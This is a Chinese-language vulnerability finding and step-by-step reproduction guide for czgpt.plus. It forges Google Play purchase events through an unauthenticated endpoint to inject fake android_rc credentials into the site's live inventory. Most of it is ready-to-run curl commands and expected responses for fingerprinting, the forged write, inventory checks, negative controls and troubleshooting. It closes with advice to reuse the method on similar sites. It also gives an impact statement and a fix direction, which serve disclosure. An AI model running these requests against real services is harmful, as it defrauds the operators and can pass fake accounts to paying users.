# czgpt.plus Google Play 采购事件零鉴权 → 真实 upsert android_rc 凭据（库存档位差分实证）

## 0. 与既有多端点条目的关系（重要，别把结论搞反）
- 既有条目 `czgpt-plus-business-endpoints-zeroauth-inventory-lock-purcha` 记录了同一个端点，但当时的交叉验证走的是 `/api/v1/kami/status`，自造 orderId 回 `not_found`，因此结论写的是「accepted:true ≠ 凭据已铸出」「未让 available_count 增长」，定级 medium。
- 本条修正该边界：`kami/status` 只覆盖 EP 成品卡命名空间，**不覆盖 android_rc 凭据池**。改用 `/api/v1/android-rc/inventory` 做同 productId 前后差分，档位由 `level=none` 实抬为 `level=low`，证明写入真实生效。
- 另：历史 finding 2551 以「kami/status not_found」判定「未铸出凭据」，同样只对 EP 命名空间成立，不适用于本条。

## 1. 目标指纹（先确认再打）
```bash
curl -sS -k --noproxy '*' https://<target>/openapi.json -o o.json
python3 -c "import json;d=json.load(open('o.json'));print(d['info'])"
```
期望：`info.title=KM 兑换凭证系统`、`info.version=8.20.1`；`components.securitySchemes` 为空（全站零声明，强信号）。该 operation 的描述逐字为：
`Upserts an android_rc credential by purchase.orderId.`

## 2. 前置条件
- 零账号 / 零 Cookie / 零 Token / 无 `X-Admin-Token`；无需任何 Google Play 签名或真实 purchaseToken。
- 必须 `curl -sS -k --noproxy '*'` 直连（平台代理会改写响应/降级 = 常见假阴性），串行 ≥2s。
- **这是写面**：单入口 ≤50 次、验证完立即停；用明显自造的 orderId / purchaseToken，不要用真实订单号。

## 3. 三步差分（核心，必须按顺序做）
### 3.1 写入前基线
```bash
T='https://<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  "$T/api/v1/android-rc/inventory?productId=oai.chatgpt.prolite"
```
期望：`200 / 135B`
```json
{"code":0,"message":"success","data":{"productId":"oai.chatgpt.prolite","credentialType":"android_rc_5x","level":"none","label":"无"}}
```

### 3.2 零鉴权零签名写入（必须嵌套 purchase 对象）
```bash
curl -sS -k --noproxy '*' -A "$UA" \
  -X POST "$T/api/v1/google-play/purchase-events" \
  -H 'Accept: application/json' -H 'Content-Type: application/json' \
  -d '{"purchase":{"orderId":"ZZQINV20261112001","packageName":"com.openai.chatgpt","productId":"oai.chatgpt.prolite","purchaseToken":"zzqinv20261112001","purchaseTime":1794400000000,"purchaseState":0,"acknowledgementState":1,"quantity":1,"kind":"androidpublisher#productPurchase"},"eventType":"PURCHASE"}'
```
期望：`200 / 55B`
```json
{"code":0,"message":"success","data":{"accepted":true}}
```

### 3.3 复读同一 inventory（决定性判据）
```bash
curl -sS -k --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  "$T/api/v1/android-rc/inventory?productId=oai.chatgpt.prolite"
```
期望：`200 / 134B`
```json
{"code":0,"message":"success","data":{"productId":"oai.chatgpt.prolite","credentialType":"android_rc_5x","level":"low","label":"低"}}
```
⇒ `level: none → low` 即证明匿名伪造事件真实 upsert 了凭据并计入可发库存，`accepted:true` 不是空转。

### 3.4 独立复现（换商品 + 全新 orderId）
对 `oai.chatgpt.pro` 重复 3.1~3.3：`none → low` 同样成立。`oai.chatgpt.plus` 若原本是 `medium/中` 则不应变化（作阴性对照，证明不是全表刷档）。

## 4. 负控（证明是真实业务逻辑，不是通配兜底）
| 负控 | 请求 | 期望 |
|---|---|---|
| 假 productId | `GET /api/v1/android-rc/inventory?productId=ZZQFAKE9911` | `200 {"code":40001,"message":"unsupported productId","data":null}`（白名单真实） |
| 重复 orderId 换 token | 同 orderId + `purchaseToken=tokdifferent999` 再 POST | `200 {"code":40902,"message":"purchase.orderId already exists with a different purchaseToken","data":null}`（幂等键真实落库） |
| 空体 / 扁平体 | `-d '{}'` 或把 purchase 字段平铺 | `200 {"code":40001,"message":"invalid request body","data":null}`（业务层真实解析，且**无 401/403 = 无鉴权层**） |

判据组合：真 productId 回档位 + 假 productId 回 unsupported + 重复单回 40902 + 档位实抬 ⇒ 写入真实且受白名单/幂等约束。

## 5. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 401 / 403 | 该版本已给端点加鉴权；或误打了后台 `/api/v1/admin/*`（那组本来就 401 `Invalid admin token`） |
| `accepted:true` 但档位不变 | ① 该 productId 当前档位已 ≥ low（`low` 是最低档，无法再下调观察）；② 换了 productId 或该实例未接 android_rc 池；③ 用 `kami/status` 查——**它查不到 android_rc 池，别用它否定本条** |
| 假 productId 也回 success | productId 白名单版本不同；从 `/static/admin.js` 或 openapi 取当前取值重测 |
| 扁平体也 accepted | 解析分支与本文不同；仍以 inventory 差分能否抬档为准 |
| 代理 502 / HTML / 字段被吞 | 改 `--noproxy '*'` 直连复测 |
| 把 accepted 当「拿到成品号」 | 边界：只写到凭据池，**取不到凭据明文**（见第 6 节） |

## 6. 影响边界（如实）
- **已实证**：零鉴权 + 零签名可向生产 android_rc 凭据池 upsert 伪造采购凭据；同 productId 库存档位由 none 实抬为 low（两个 productId 各复现一次）；写入受真实白名单（40001）与真实幂等键（40902）约束。
- **未实证**：未取回凭据的账号/口令明文——`/api/v1/admin/credentials`、`/api/v1/admin/system-configs`、`/api/v1/admin/backend-api/inspect` 均 `401 {"detail":"Invalid admin token"}`；`/api/v1/kami/task/<id>` 回 `Task not found`。故止于「凭据池污染 / 零支付刷可发库存」，不宣称零元拿到可登录成品号。
- 危害：匿名者可零成本、无限次向生产池注入伪造采购产生的 android_rc 凭据，污染下游发卡库存（付款用户可能拿到伪造账号），并可批量刷高档位制造虚假库存信号。
- 修复方向：该端点必须验 Google Play 服务端签名/RSA 校验与 packageName+productId 一致性；写入需服务端账号或双向认证；库存档位只应由校验通过的采购计算，并对同一 IP/设备做频控。

## 7. 复用判据（同族站）
凡 `{code,message,data}` 结构、openapi `securitySchemes` 为空的 FastAPI 系兑换/充值站：先 `GET /openapi.json` 找 `purchase-events` / `inventory` 一族，再按「假 productId 应得业务错误码而非 401」二分法判活；命中后用 **inventory 档位前后差分**做闭环，不要用 `kami/status`（命名空间不匹配，会假阴性）。